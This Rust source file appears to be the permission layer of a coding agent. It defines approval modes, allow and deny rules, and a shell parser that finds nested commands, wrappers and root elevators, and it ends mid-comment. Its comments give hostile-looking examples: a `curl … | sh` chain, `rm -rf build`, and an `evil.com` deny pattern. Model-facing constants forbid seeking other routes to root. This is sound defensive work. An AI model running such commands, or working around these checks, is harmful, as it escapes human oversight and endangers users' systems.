//! What runs without asking: the mode, the kept rules (`permissions` in settings), and what the person said
//! "always" to in this session.

use std::cell::OnceCell;
use std::sync::{Arc, RwLock};

use ca_tools::Kind;
use serde_json::Value;

mod copy;
pub(crate) mod outside;
mod reach;
pub mod why;
mod words;

use why::{Ground, Ruling};
use words::{
    Heredoc, Word, closing_ansi, heredoc, heredoc_end, line_end, shell_words, substitutions, unescaped_ticks, words,
};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    /// Reads run; edits and commands ask.
    Ask,
    /// Reads and edits run; commands ask.
    AutoEdit,
    /// Reads run; anything that changes something is refused.
    Plan,
    /// Everything runs: for a folder you can throw away.
    Yolo,
}

impl Mode {
    pub fn parse(word: &str) -> Option<Self> {
        Some(match word {
            "ask" => Mode::Ask,
            "auto-edit" | "autoedit" | "auto" => Mode::AutoEdit,
            "plan" => Mode::Plan,
            "yolo" => Mode::Yolo,
            _ => return None,
        })
    }

    pub fn name(self) -> &'static str {
        match self {
            Mode::Ask => "ask",
            Mode::AutoEdit => "auto-edit",
            Mode::Plan => "plan",
            Mode::Yolo => "yolo",
        }
    }

    /// How much runs without asking: plan the least, then ask, auto-edit, yolo.
    fn reach(self) -> u8 {
        match self {
            Mode::Plan => 0,
            Mode::Ask => 1,
            Mode::AutoEdit => 2,
            Mode::Yolo => 3,
        }
    }

    /// The one of the two that lets less run.
    pub fn stricter(self, other: Mode) -> Mode {
        if other.reach() < self.reach() { other } else { self }
    }

    /// What the mode lets run, as the model is told when it changes.
    pub fn allows(self) -> &'static str {
        match self {
            Mode::Ask => "file edits and commands ask the person first",
            Mode::AutoEdit => "file edits run without asking; commands ask the person first",
            Mode::Plan => {
                "nothing is changed (no edits, no commands) until the person approves a plan. Investigate with grep and read_file (explore sub-agents read widely for you); when a requirement is ambiguous, ask the person in your answer. Then call the plan tool with the goal, the files to change, the steps each with its check, and the risks. Run nothing that changes anything"
            }
            Mode::Yolo => "file edits and commands run without asking",
        }
    }
}

/// The session's mode as the person sets it, while a turn runs too: the session's agent, its copies (the crew, the
/// sub-agents at work, a loop's run) and whoever changes it (the IDE's driver, the terminal's keys) hold the same
/// one, so a change applies to the next call at once, and a question that waits is decided again.
#[derive(Debug)]
pub struct LiveMode {
    tx: tokio::sync::watch::Sender<Mode>,
    /// Why the mode cannot be changed (the managed settings file locks it), once it is locked.
    lock: std::sync::OnceLock<String>,
}

impl LiveMode {
    pub fn new(mode: Mode) -> Arc<Self> {
        Arc::new(LiveMode { tx: tokio::sync::watch::Sender::new(mode), lock: std::sync::OnceLock::new() })
    }

    pub fn get(&self) -> Mode {
        *self.tx.borrow()
    }

    /// The mode is `mode` and stays so: every `set` after this changes nothing. `why` is what is said when someone
    /// tries.
    pub fn lock(&self, mode: Mode, why: String) {
        self.tx.send_if_modified(|m| std::mem::replace(m, mode) != mode);
        let _ = self.lock.set(why);
    }

    /// Why the mode cannot be changed, when it is locked.
    pub fn locked(&self) -> Option<&str> {
        self.lock.get().map(String::as_str)
    }

    /// The mode changed; `false` when it was that already, or when it is locked.
    pub fn set(&self, mode: Mode) -> bool {
        if self.lock.get().is_some() {
            return false;
        }
        self.tx.send_if_modified(|m| {
            let changed = *m != mode;
            *m = mode;
            changed
        })
    }

    /// Told of each change from now on.
    pub fn watch(&self) -> tokio::sync::watch::Receiver<Mode> {
        self.tx.subscribe()
    }
}

/// A kept rule: a tool's name, with a pattern in brackets matched against its subject (`*` is anything):
/// `run_shell(npm test*)`, `edit_file`, `read_file(.env*)`, `mcp__tickets__*`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Rule {
    tool: String,
    pattern: Option<String>,
}

/// Whether a tool's subject is a command line, which the rules read as a shell does.
pub(crate) fn runs_its_subject(tool: &str) -> bool {
    matches!(tool, "run_shell" | ca_tools::profile::NAME)
}

/// Whether a tool runs a command of the project's, which may change files that no result names.
pub(crate) fn runs_commands(tool: &str) -> bool {
    runs_its_subject(tool) || matches!(tool, crate::debugger::NAME | ca_tools::flaky::NAME)
}

impl Rule {
    pub fn parse(text: &str) -> Option<Self> {
        let t = text.trim();
        if t.is_empty() {
            return None;
        }
        match t.split_once('(') {
            Some((tool, rest)) => {
                let pattern = rest.strip_suffix(')')?;
                Some(Rule { tool: tool.trim().to_string(), pattern: Some(pattern.to_string()) })
            }
            None => Some(Rule { tool: t.to_string(), pattern: None }),
        }
    }

    /// As it is written in the settings.
    fn written(&self) -> String {
        match &self.pattern {
            Some(p) => format!("{}({p})", self.tool),
            None => self.tool.clone(),
        }
    }

    /// Whether a deny rule refuses a call. A command is matched by everything it is seen to run ([`reach::Reach`]):
    /// whole and part by part (`run_shell(rm *)` refuses `make && rm -rf build` too), by its program's name
    /// (`/bin/rm`), past what starts it (`env`, `xargs`, `find -exec`, `if`), and in what runs inside it: `$(…)`,
    /// backticks, `<(…)` and the script of `sh -c`. One nested past the bound is refused. This is best-effort; the
    /// sandbox is the real boundary. `reach` is read once for all the rules.
    fn matches(&self, tool: &str, subject: &str, reach: &OnceCell<reach::Reach>) -> bool {
        if !wildcard(&self.tool, tool) {
            return false;
        }
        let Some(p) = &self.pattern else { return true };
        if tool == ca_tools::web::NAME {
            return web_pattern(p, subject, DENY);
        }
        if tool == crate::code_mode::RUN_CODE {
            return [subject, crate::code_mode::without_mark(subject), crate::code_mode::code_of(subject)]
                .iter()
                .any(|s| wildcard(p, s));
        }
        if !runs_its_subject(tool) {
            return wildcard(p, subject);
        }
        reach.get_or_init(|| reach::reach(waits(subject).2)).refused_by(p)
    }

    /// Whether an allow rule passes a call. A command passes only when it is plain (see [`Scan::plain`]) and every
    /// part matches: `run_shell(npm test*)` passes `npm test a && npm test b`, not `npm test; curl … | sh`. A rule
    /// written as a chain (`cd web && npm test*`) passes the same chain, part by part and with the same operators.
    fn matches_all(&self, tool: &str, subject: &str) -> bool {
        if !wildcard(&self.tool, tool) {
            return false;
        }
        let Some(p) = &self.pattern else { return true };
        if tool == ca_tools::web::NAME {
            return web_pattern(p, subject, !DENY);
        }
        if tool == crate::code_mode::RUN_CODE {
            use crate::code_mode::{MarkLed, begins_with_a_mark, code_of, mark_led, without_mark};
            // A pattern written for the mark is matched against the subject whole: a full run whose program begins
            // `[safe] ` (valid Python) is `[full] [safe] …`, which `run_code([safe] *)` never passes. One that is only
            // a mark's start (`[f*`) is the program's, as it was before runs had a mark, and passes no program that
            // itself begins with a mark: there it could be read as the mark's.
            let program = [without_mark(subject), code_of(subject)];
            return match mark_led(p) {
                MarkLed::Whole => wildcard(p, subject),
                MarkLed::Partly => !begins_with_a_mark(code_of(subject)) && program.iter().any(|s| wildcard(p, s)),
                MarkLed::No => program.iter().any(|s| wildcard(p, s)),
            };
        }
        if !runs_its_subject(tool) {
            return wildcard(p, subject);
        }
        let s = scan(waits(subject).2);
        if !s.plain || s.parts.is_empty() {
            return false;
        }
        let wanted = scan(p);
        s.parts.iter().all(|part| wildcard(p, part))
            || (wanted.parts.len() == s.parts.len()
                && wanted.ops == s.ops
                && wanted.parts.iter().zip(&s.parts).all(|(w, part)| wildcard(w, part)))
    }
}

const DENY: bool = true;

/// A `web_fetch` rule's pattern against the host of the address (its subject): `domain:example.com` is that host and
/// every subdomain of it (`domain:*.example.com` and other wildcards as everywhere); a pattern with no `domain:` is
/// matched against the host whole.
/// A pattern written as an address (`https://evil.com/*`) has a scheme and a path the subject, the host, does not have:
/// a deny rule reads the host out of it (it must not do nothing), an allow rule never passes by it (it must not allow
/// more than was written).
fn web_pattern(pattern: &str, host: &str, deny: bool) -> bool {
    let mut p = pattern.trim().to_ascii_lowercase();
    if !p.starts_with("domain:") && (p.contains("://") || p.contains('/')) {
        if !deny {
            return false;
        }
        let rest = p.split_once("://").map_or(p.as_str(), |(_, r)| r);
        p = rest.split('/').next().unwrap_or("").rsplit('@').next().unwrap_or("").to_string();
    }
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    match p.strip_prefix("domain:") {
        Some(d) => {
            let d = d.trim().trim_end_matches('.');
            host == d || host.strip_suffix(d).is_some_and(|front| front.ends_with('.')) || wildcard(d, &host)
        }
        None => wildcard(&p, &host),
    }
}

/// A command line as a shell reads it, for the rules.
#[derive(Debug, Default)]
struct Scan {
    /// Split at `&&`, `||`, `;`, `|`, `|&`, a lone `&` and line breaks (outside quotes), each trimmed.
    parts: Vec<String>,
    /// The operator between each part and the next.
    ops: Vec<String>,
    /// What runs inside it: the commands of `$(…)`, backticks, `<(…)`, `>(…)` and `${ …; }`, and the script of
    /// `sh -c`, `cmd /c` and `pwsh -Command`.
    inner: Vec<String>,
    /// No line break, lone `&`, redirect, backslash, unclosed quote, parenthesis, command run inside it, `$` but as
    /// `$NAME` or `${NAME}`, shell given a script, or quoting another shell reads differently: what an allow rule or
    /// "always" may pass, since its parts are all that runs.
    plain: bool,
    /// The here-documents, each with the part that reads it. Only in the reading that knows them ([`Reading::shell`]).
    bodies: Vec<(usize, String)>,
    /// A quote never closes.
    open: bool,
}

/// How a command line is read.
#[derive(Debug, Clone, Copy)]
struct Reading {
    /// With what only cmd.exe reads differently.
    cmd: bool,
    /// As sh and its kin read it: a here-document's text is no command, and `$'…'` may hold an escaped quote. Allow
    /// rules and "always" are not judged by this reading, so that it never lets one pass more.
    shell: bool,
    /// A `#` that begins a word begins a comment, whose quotes open nothing (not so in cmd.exe).
    comments: bool,
}

/// The parts of a command line, split at `&&`, `||`, `;`, `|`, `|&`, a lone `&` and line breaks (outside quotes).
pub fn command_parts(command: &str) -> Vec<String> {
    scan(command).parts
}

fn scan(command: &str) -> Scan {
    scan_for(command, cfg!(windows))
}

/// A command line as the shells read it, with what only cmd.exe reads differently when `cmd` (it is a shell only on
/// Windows).
fn scan_for(command: &str, cmd: bool) -> Scan {
    scan_as(command, Reading { cmd, shell: false, comments: false })
}

fn scan_as(command: &str, how: Reading) -> Scan {
    let cmd = how.cmd;
    // The here-documents whose text begins at the next line break; none is looked for after one that never ends.
    let mut pending: Vec<(usize, Heredoc)> = Vec::new();
    let mut heredocs = how.shell;
    // The last character that a backslash escaped: a blank there does not end a word.
    let mut escaped = usize::MAX;
    // How many parentheses are open since a `((`: 0 outside arithmetic.
    let mut arithmetic = 0usize;
    let mut bodies: Vec<(usize, String)> = Vec::new();
    let chars: Vec<char> = command.chars().collect();
    let mut s = Scan { plain: true, ..Default::default() };
    // Each part as it was cut, with the operator that ended it.
    let mut cut: Vec<(String, &str)> = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let mut i = 0;
    // cmd.exe expands `%NAME%` (and `%NAME:"=%`, which takes a quote away) before it reads quotes.
    if cmd && command.matches('%').count() > 1 {
        s.plain = false;
    }
    while i < chars.len() {
        let c = chars[i];
        let next = chars.get(i + 1).copied();
        if how.shell && quote.is_none() {
            let after = |at: usize| chars[at].is_whitespace() || matches!(chars[at], ';' | '&' | '|' | '(' | ')');
            // An escaped line break is nothing, so what counts is what stands before its backslash.
            let begins = match i.checked_sub(1) {
                None => true,
                Some(b) if b == escaped => chars[b] == '\n' && b.checked_sub(2).is_none_or(after),
                Some(b) => after(b),
            };
            if c == '#' && how.comments && begins {
                i = line_end(&chars, i);
                continue;
            }
            if c == '$' && next == Some('\'') {
                let stop = (closing_ansi(&chars, i + 2) + 1).min(chars.len());
                cur.extend(&chars[i..stop]);
                s.plain = false;
                i = stop;
                continue;
            }
            match c {
                '(' if arithmetic > 0 || next == Some('(') => arithmetic += 1,
                ')' => arithmetic = arithmetic.saturating_sub(1),
                _ => {}
            }
            if c == '<' && next == Some('<') {
                s.plain = false;
                // `<<` in arithmetic shifts.
                let found = if heredocs && arithmetic == 0 { heredoc(&chars, i) } else { None };
                let stop = found.as_ref().map_or(i + 2 + usize::from(chars.get(i + 2) == Some(&'<')), |h| h.stop);
                cur.extend(&chars[i..stop]);
                pending.extend(found.map(|h| (cut.len(), h)));
                i = stop;
                continue;
            }
        }
        // PowerShell takes curly quotes for quotes, and a carriage return for a line break, wherever they are.
        if ('\u{2018}'..='\u{201e}').contains(&c) || c == '\r' {
            s.plain = false;
        }
        // A `$` outside single quotes is plain only as `$NAME`, `${NAME}`, or one that starts nothing. Bash evaluates
        // arithmetic in `$[…]` and in `${x:offset}` (which runs what a variable's subscript holds), expands
        // `${x@P}`, and runs `${ …; }` and `${| …; }` as commands.
        if c == '$' && quote != Some('\'') && next == Some('{') {
            let end = closing_brace(&chars, i + 2, quote == Some('"'));
            let body: String = chars[i + 2..end.min(chars.len())].iter().collect();
            // What is in it may run (`${ …; }`, `${x:-$(…)}`): a deny rule looks there too.
            if !is_name(&body) {
                s.plain = false;
                s.inner.push(body.strip_prefix('|').unwrap_or(&body).to_string());
            }
            let stop = (end + 1).min(chars.len());
            cur.extend(&chars[i..stop]);
            i = stop;
            continue;
        }
        if c == '$' && quote != Some('\'') {
            let starts_nothing = match next {
                None => true,
                Some(n) => n.is_whitespace() || (n == '"' && quote == Some('"')),
            };
            if !starts_nothing && !next.is_some_and(|n| n.is_ascii_alphanumeric() || n == '_' || n == '(') {
                s.plain = false;
            }
        }
        // What runs inside: live outside quotes and inside double ones.
        let opens = match c {
            '$' if next == Some('(') && quote != Some('\'') => Some(2),
            '<' | '>' if next == Some('(') && quote.is_none() => Some(2),
            '`' if quote != Some('\'') => Some(1),
            _ => None,
        };
        if let Some(skip) = opens {
            let start = i + skip;
            let end = if c == '`' { closing_tick(&chars, start) } else { closing(&chars, start, '(', ')') };
            let inner = &chars[start..end.min(chars.len())];
            s.inner.push(if c == '`' { unescaped_ticks(inner) } else { inner.iter().collect() });
            s.plain = false;
            let stop = (end + 1).min(chars.len());
            cur.extend(&chars[i..stop]);
            i = stop;
            continue;
        }
        match quote {
            Some('\'') if c == '\'' => quote = None,
            // cmd.exe has no single quotes: what would part a command there is live, and a `"` opens a quote there.
            // A backtick stays: builtins that take a variable's name (`test -v`, `printf -v`, `read`) run it from
            // a subscript (`'a[`…`]'`).
            Some('\'') if matches!(c, ';' | '&' | '|' | '<' | '>' | '(' | ')' | '\n' | '`') || (cmd && c == '"') => {
                s.plain = false
            }
            Some('\'') => {}
            Some(_) if c == '"' => quote = None,
            // An escaped character: cmd.exe has no escapes, and a hidden `'` or `;` outside quotes reads
            // differently here than in the shell, so the command is not plain.
            _ if c == '\\' => {
                s.plain = false;
                cur.push(c);
                i += 1;
                if let Some(n) = next {
                    cur.push(n);
                }
                escaped = i;
                i += 1;
                continue;
            }
            Some(_) => {}
            None if c == '\'' || c == '"' => quote = Some(c),
            // What other shells read differently: `(…)` runs a command in fish and PowerShell (a subshell in sh),
            // and `^` escapes a quote in cmd.exe. (Bash's `$'…'`, which hides an escaped quote, is a `$` that is
            // not plain.)
            None if c == '(' || c == ')' || (c == '^' && matches!(next, Some('\'' | '"'))) => s.plain = false,
            None if c == '>' || c == '<' || (c == '&' && next == Some('>')) => {
                // A redirect, with `>&`, `>>`, `>|`, `&>` and `<&` kept whole.
                s.plain = false;
                cur.push(c);
                if matches!(next, Some('&' | '>' | '|')) {
                    cur.push(next.unwrap_or_default());
                    i += 1;
                }
                i += 1;
                continue;
            }
            None if c == ';' || c == '\n' || c == '|' || c == '&' => {
                let op = match (c, next) {
                    ('&', Some('&')) => "&&",
                    ('|', Some('|')) => "||",
                    ('|', Some('&')) => "|&",
                    ('&', _) => "&",
                    ('|', _) => "|",
                    (';', _) => ";",
                    _ => "\n",
                };
                if op == "\n" || op == "&" {
                    s.plain = false;
                }
                cut.push((std::mem::take(&mut cur), op));
                arithmetic = 0;
                i += op.len();
                for (part, h) in if op == "\n" { std::mem::take(&mut pending) } else { Vec::new() } {
                    // One that never ends is read as commands, as it is where the shell knows no here-documents.
                    let Some((end, after)) = heredoc_end(&chars, i, &h) else {
                        heredocs = false;
                        break;
                    };
                    if !h.quoted {
                        s.inner.extend(substitutions(&chars[i..end]));
                    }
                    bodies.push((part, chars[i..end].iter().collect()));
                    i = after;
                }
                continue;
            }
            None => {}
        }
        cur.push(c);
        i += 1;
    }
    if quote.is_some() {
        s.open = true;
        s.plain = false;
    }
    cut.push((cur, ""));
    // The part's place among those kept below.
    let mut kept_before = Vec::with_capacity(if bodies.is_empty() { 0 } else { cut.len() });
    if !bodies.is_empty() {
        let mut n = 0;
        for (p, _) in &cut {
            kept_before.push(n);
            n += usize::from(!p.trim().is_empty());
        }
    }
    s.bodies = bodies.into_iter().map(|(part, text)| (kept_before[part], text)).collect();
    // An empty part goes with the operator that ended it, so `a ; ; b` is `a ; b`, and the last part's operator
    // (`a && b;`) is no operator between parts.
    let kept: Vec<(String, &str)> =
        cut.into_iter().map(|(p, op)| (p.trim().to_string(), op)).filter(|(p, _)| !p.is_empty()).collect();
    s.ops = kept.iter().take(kept.len().saturating_sub(1)).map(|(_, op)| op.to_string()).collect();
    s.parts = kept.into_iter().map(|(p, _)| p).collect();
    for part in &s.parts {
        if let Some(script) = shell_script(part) {
            s.inner.push(script);
            s.plain = false;
        }
    }
    s
}

/// A variable's name, as `${NAME}` holds it: letters, digits and `_`, not starting with a digit, or a number.
fn is_name(text: &str) -> bool {
    let mut chars = text.chars();
    match chars.next() {
        Some(c) if c.is_ascii_digit() => text.chars().all(|c| c.is_ascii_digit()),
        Some(c) if c.is_ascii_alphabetic() || c == '_' => chars.all(|c| c.is_ascii_alphanumeric() || c == '_'),
        _ => false,
    }
}

/// Where `$(`, `<(`, `>(` or `${` opened at `start` closes: the index of its `close`, past nested pairs and quotes,
/// or the end of the line when it never does.
fn closing(chars: &[char], start: usize, open: char, close: char) -> usize {
    closing_as(chars, start, open, close, false)
}

/// As [`closing`], for `${`: inside double quotes (`"${a:-it's}"`) a single quote in it is only itself.
fn closing_brace(chars: &[char], start: usize, in_double: bool) -> usize {
    closing_as(chars, start, '{', '}', in_double)
}

fn closing_as(chars: &[char], start: usize, open: char, close: char, in_double: bool) -> usize {
    let (mut depth, mut quote, mut i) = (0usize, None::<char>, start);
    // The `case`s that are open: the parenthesis after a pattern of theirs (`a)`) closes nothing.
    let mut cases = 0usize;
    // Commands may hold a here-document or a comment, whose quotes and parentheses close nothing; arithmetic
    // (`$((…))`) and `${…}` hold neither.
    let mut commands = open == '(' && chars.get(start) != Some(&'(');
    let mut pending: Vec<Heredoc> = Vec::new();
    while i < chars.len() {
        let c = chars[i];
        match quote {
            Some(q) if c == q => quote = None,
            Some('"') if c == '\\' => i += 1,
            Some(_) => {}
            None if c == '\\' => i += 1,
            None if c == '\'' && in_double => {}
            None if c == '\'' || c == '"' => quote = Some(c),
            None if commands && c == 'c' && shell_word(chars, start, i, "case") => cases += 1,
            None if commands && c == 'e' && cases > 0 && shell_word(chars, start, i, "esac") => cases -= 1,
            None if commands && c == '<' && chars.get(i + 1) == Some(&'<') => {
                let found = heredoc(chars, i);
                i = found.as_ref().map_or(i + 2 + usize::from(chars.get(i + 2) == Some(&'<')), |h| h.stop);
                pending.extend(found);
                continue;
            }
            None if commands && c == '\n' && !pending.is_empty() => {
                i += 1;
                for h in std::mem::take(&mut pending) {
                    let Some((_, after)) = heredoc_end(chars, i, &h) else {
                        commands = false;
                        break;
                    };
                    i = after;
                }
                continue;
            }
            // One with no line after it would leave the pair open: what follows is read instead.
            None if commands && c == '#' && i > start && chars[i - 1].is_whitespace() => {
                let end = line_end(chars, i);
                if end < chars.len() {
                    i = end;
                    continue;
                }
                commands = false;
            }
            None if c == open => depth += 1,
            None if c == close && depth == 0 && cases > 0 => {}
            None if c == close && depth == 0 => return i,
            None if c == close => depth -= 1,
            None => {}
        }
        i += 1;
    }
    chars.len()
}

/// Whether `word` stands at `at` where a command begins (after `start`, a line break, `;`, `&`, `|` or a parenthesis),
/// so that it is the shell's own and not an argument (`echo case`).
fn shell_word(chars: &[char], start: usize, at: usize, word: &str) -> bool {
    let end = at + word.len();
    end <= chars.len()
        && word.chars().eq(chars[at..end].iter().copied())
        && chars.get(end).is_none_or(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | ')'))
        && chars[start..at]
            .iter()
            .rev()
            .find(|c| !matches!(c, ' ' | '\t'))
            .is_none_or(|c| matches!(c, '\n' | ';' | '&' | '|' | '(' | ')'))
}

/// Where a backtick opened at `start` closes, past escaped ones.
fn closing_tick(chars: &[char], start: usize) -> usize {
    let mut i = start;
    while i < chars.len() {
        match chars[i] {
            '\\' => i += 1,
            '`' => return i,
            _ => {}
        }
        i += 1;
    }
    chars.len()
}

/// The last name of a path, the same on every system: `/usr/bin/rm` is `rm`.
fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

/// A part with its program named as a bare name (`/bin/rm -rf x` is `rm -rf x`); `None` when that changes nothing.
fn by_name(part: &str) -> Option<String> {
    let (first, rest) = part.split_once(char::is_whitespace).unwrap_or((part, ""));
    let program = words(first).into_iter().next()?;
    // A variable set to a path is no program.
    if first.split_once('=').is_some_and(|(n, _)| is_name(n)) {
        return None;
    }
    let named = base_name(&program);
    (named != first).then(|| if rest.is_empty() { named.to_string() } else { format!("{named} {rest}") })
}

/// The shells that read a script as sh does, or nearly.
const SHELLS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "ash", "mksh", "fish", "csh", "tcsh", "rbash"];

/// The script a part gives a shell to run: `sh -c 'rm …'`, `bash -lc "…"`, `cmd /c …`, `pwsh -Command …`, also
/// past a program that starts it (`env sh -c …`, `sudo bash -c …`). PowerShell takes any shortening of
/// `-Command` and `-EncodedCommand`, and Windows PowerShell runs its first other word as a command, so any word
/// past its flags starts a script.
fn shell_script(part: &str) -> Option<String> {
    let w = words(part);
    let named = |p: &String| {
        let n = base_name(p).to_ascii_lowercase();
        n.strip_suffix(".exe").map(str::to_string).unwrap_or(n)
    };
    let (shell, name) = w
        .iter()
        .enumerate()
        .map(|(i, p)| (i, named(p)))
        .find(|(_, n)| SHELLS.contains(&n.as_str()) || matches!(n.as_str(), "cmd" | "pwsh" | "powershell"))?;
    let rest = &w[shell + 1..];
    match name.as_str() {
        "cmd" => {
            let at = rest.iter().position(|a| {
                let a = a.to_ascii_lowercase();
                a.starts_with("/c") || a.starts_with("/k")
            })?;
            let script: Vec<&str> = std::iter::once(&rest[at][2..])
                .chain(rest[at + 1..].iter().map(String::as_str))
                .filter(|a| !a.is_empty())
                .collect();
            (!script.is_empty()).then(|| script.join(" "))
        }
        "pwsh" | "powershell" => {
            let flag = |a: &str| a.starts_with('-') || a.starts_with('/');
            let command = |a: &str| {
                let a = a.to_ascii_lowercase().replacen('/', "-", 1);
                a.len() > 1
                    && (["-command", "-commandwithargs", "-encodedcommand"].iter().any(|f| f.starts_with(&a))
                        || a == "-ec")
            };
            let at = match rest.iter().position(|a| command(a)) {
                Some(f) => f + 1,
                None => rest.iter().position(|a| !flag(a))?,
            };
            (at < rest.len()).then(|| rest[at..].join(" "))
        }
        _ => {
            if let Some(script) = rest.iter().find_map(|a| a.strip_prefix("--command=")) {
                return Some(script.to_string());
            }
            let flag = rest
                .iter()
                .position(|a| a == "--command" || (a.starts_with('-') && !a.starts_with("--") && a.contains('c')))?;
            // More options may stand between the flag and the script (`bash -c -e '…'`, `bash -c -o pipefail '…'`).
            let mut at = flag + 1;
            while let Some(a) = rest.get(at).filter(|a| a.starts_with(['-', '+'])) {
                at += 1 + usize::from(!a.starts_with("--") && a.ends_with(['o', 'O']));
            }
            rest.get(at).or_else(|| rest.get(flag + 1)).cloned()
        }
    }
}

/// The programs that run a command as another user, root unless told otherwise: Linux's and the BSDs', polkit's,
/// systemd's, and Windows' (`gsudo`, `runas`).
const ELEVATORS: &[&str] = &["sudo", "sudoedit", "sudo-rs", "su", "doas", "pkexec", "run0", "gsudo", "runas"];

/// How deep a command may hold another before it is asked about, or refused by a deny rule, rather than read further.
const MOST_NESTED: u8 = 8;

/// What a model whose server takes no pictures is told when it asks for one of the screen.
pub const SCREEN_UNSEEN: &str =
    "This model cannot see pictures: none was taken of the screen. Say so. The person can choose a model that sees.";

/// The same where its server takes a person's pictures and none from a tool: the person can add one themself.
pub const SCREEN_UNTAKEN: &str = "This model's server takes no pictures from tools: none was taken of the screen. Say so. The person can type /screenshot, which adds one to their next message.";

/// What the model is told where a picture of the screen would be asked about and nobody is there.
pub const SCREEN_REFUSAL: &str = "This run cannot ask, and a picture of the screen is taken only on the person's word: none was taken. Go on without it, and say so. The person can allow it with screenshot under permissions.allow in their own settings.";

/// What these refuse to run as root unasked: a run that cannot ask says this to the model.
pub const ROOT_REFUSAL: &str = "This command runs as root (sudo, su, doas, pkexec or run0), which always asks the person first, and this run cannot ask: it was not run. Do not look for another way to gain root: ask the person to run it themselves in a terminal.";

/// Programs that run the rest of their words as a command (`env`, `xargs`, `nohup`, …), with the flags of theirs
/// that take a value of their own in the next word.
fn wrapper(name: &str) -> Option<&'static [&'static str]> {
    Some(match name {
        "env" => &["-u", "--unset", "-C", "--chdir", "-P", "-a", "--argv0"],
        "xargs" => &[
            "-I",
            "-J",
            "-R",
            "-S",
            "-n",
            "-P",
            "-d",
            "-E",
            "-L",
            "-s",
            "-a",
            "--delimiter",
            "--arg-file",
            "--max-args",
            "--max-procs",
            "--max-chars",
            "--process-slot-var",
        ],
        "parallel" => &["-j", "--jobs", "-n", "-N", "-L", "-I", "-a", "--arg-file", "-S", "--colsep", "-C", "-d"],
        "nice" => &["-n", "--adjustment"],
        "ionice" => &["-c", "-n", "-p", "-P", "-u", "--class", "--classdata"],
        "timeout" | "gtimeout" => &["-s", "-k", "--signal", "--kill-after"],
        "stdbuf" => &["-i", "-o", "-e", "--input", "--output", "--error"],
        "exec" => &["-a"],
        "flock" => &["-w", "-E", "--wait", "--timeout", "--conflict-exit-code"],
        "time" | "gtime" => &["-o", "-f", "--output", "--format"],
        "caffeinate" => &["-t", "-w"],
        "strace" | "ltrace" => {
            &["-o", "-e", "-p", "-E", "-u", "-s", "-S", "-P", "-a", "-b", "-I", "-O", "-X", "-n", "-l"]
        }
        "nsenter" => &["-t", "--target", "-S", "--setuid", "-G", "--setgid"],
        "unshare" => &["-S", "--setuid", "-G", "--setgid", "-R", "--root", "-w", "--wd"],
        "numactl" => &[
            "-N",
            "-m",
            "-C",
            "-p",
            "-i",
            "--cpunodebind",
            "--membind",
            "--physcpubind",
            "--preferred",
            "--interleave",
        ],
        "cpulimit" => &["-l", "-p", "-e"],
        "sudo" | "sudo-rs" | "gsudo" => &[
            "-u", "--user", "-g", "--group", "-C", "-h", "--host", "-p", "--prompt", "-U", "-D", "--chdir", "-R", "-T",
            "-r", "-t",
        ],
        "doas" => &["-u", "-C"],
        "pkexec" | "run0" => &["-u", "--user", "-g", "--group", "-D", "--chdir"],
        "runuser" => &["-u", "--user", "-g", "--group", "-G", "--supp-group"],
        "systemd-run" => &[
            "-p",
            "--property",
            "-u",
            "--unit",
            "-E",
            "--setenv",
            "-M",
            "--machine",
            "-H",
            "--host",
            "--slice",
            "--working-directory",
            "--uid",
            "--gid",
            "--nice",
            "--description",
            "--service-type",
        ],
        "setpriv" => &[
            "--reuid",
            "--regid",
            "--ruid",
            "--euid",
            "--rgid",
            "--egid",
            "--groups",
            "--inh-caps",
            "--ambient-caps",
            "--bounding-set",
            "--securebits",
            "--pdeathsig",
            "--selinux-label",
            "--apparmor-profile",
        ],
        "chroot" => &["-u", "-g", "-G", "--userspec", "--groups"],
        // Its first word is the file it writes (on Linux it takes its command with `-c`).
        "script" => &["-c", "-I", "-O", "-B", "-T", "-m", "-E", "-o"],
        "xvfb-run" => &["-n", "-e", "-f", "-s", "-p", "-w", "--server-num", "--server-args"],
        "taskset" | "chrt" | "nohup" | "command" | "builtin" | "setsid" | "unbuffer" | "entr" | "busybox"
        | "toybox" | "fakeroot" | "prlimit" | "noglob" | "nocorrect" | "call" => &[],
        "watch" => &["-n", "--interval"],
        _ => return None,
    })
}

/// How many wrappers may start one another before the rest is taken for a trick.
const MOST_WRAPPERS: usize = 32;

/// Whether a flag's value is the next word: the flag itself, or letters written together that end in it (`-0n 1`),
/// where none before it takes the rest as its value (`-n1`).
fn takes_next(takes: &[&str], flag: &str) -> bool {
    let letter = |c: char| takes.iter().any(|t| t.len() == 2 && t.ends_with(c));
    takes.contains(&flag)
        || (flag.len() > 2 && !flag.starts_with("--") && flag.starts_with('-') && {
            let mut letters = flag[1..].chars();
            letters.next_back().is_some_and(letter) && !letters.any(letter)
        })
}

/// Past options and their values from `at`: the first word that is neither.
fn past_flags(takes: &[&str], w: &[&str], mut at: usize) -> usize {
    while let Some(a) = w.get(at).filter(|a| a.starts_with('-')) {
        at += 1 + usize::from(takes_next(takes, a));
    }
    at
}

/// Where the program that the wrapper `name` at `at` runs stands: past its flags (and their values), the variables
/// `env` sets, and the words of its own (`timeout`'s length, `flock`'s file). None when it is no wrapper, or only
/// looks a name up (`command -v`).
fn past_wrapper(name: &str, w: &[&str], at: usize) -> Option<usize> {
    let takes = wrapper(name)?;
    let looks_up = |a: &&str| a.starts_with('-') && !a.starts_with("--") && a.contains(['v', 'V']);
    if name == "command" && w.get(at + 1).is_some_and(looks_up) {
        return None;
    }
    let mut at = past_flags(takes, w, at + 1);
    while matches!(name, "env" | "sudo" | "sudo-rs" | "doas") && w.get(at).is_some_and(|a| a.contains('=')) {
        at = past_flags(takes, w, at + 1);
    }
    // A word of bash's own, so variables and other such words may follow it (`time A=1 x`, `time ! x`).
    while name == "time" && w.get(at).is_some_and(|a| a.contains('=') || SHELL_WORDS.contains(a)) {
        at += 1;
    }
    if matches!(name, "timeout" | "gtimeout" | "taskset" | "flock" | "chroot" | "script")
        || (name == "chrt" && w.get(at).is_some_and(|a| a.parse::<u32>().is_ok()))
    {
        at += 1;
    }
    Some(at)
}

/// How much of a command's text may be read before it is taken for a trick, in bytes: what runs inside it is read
